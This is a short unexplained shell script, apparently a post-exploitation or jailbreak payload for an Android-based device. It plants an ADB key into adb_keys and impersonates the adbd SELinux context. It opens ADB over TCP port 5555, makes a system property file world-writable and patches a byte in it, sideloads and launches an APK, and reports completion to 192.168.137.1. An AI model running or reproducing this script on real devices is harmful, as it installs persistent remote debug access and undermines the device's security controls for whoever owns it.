echo -1000>/proc/self/oom_score_adj
mkdir -p /data/misc/adb
cp adbkey.pub /data/misc/adb/adb_keys
chown 1000:2000 /data/misc/adb/adb_keys
chmod 640 /data/misc/adb/adb_keys
echo -n u:r:adbd:s0>/proc/self/attr/current
setprop service.adb.tcp.port 5555
echo -n u:r:usbd:s0>/proc/self/attr/current
setprop ctl.restart adbd
F=/dev/__properties__/u:object_r:vendor_audio_prop:s0
chmod 666 $F
N=$(grep -abo forbid_i $F|head -1|cut -d: -f1)
[ -n "$N" ]&&printf '\x01'|dd of=$F bs=1 seek=$((N-92)) conv=notrunc
pm install /data/local/tmp/pfp.apk
am start com.playfieldportal.launcher/.MainActivity
curl -sS -o /dev/null --data "RC_DONE" http://192.168.137.1/rb 2>/dev/null
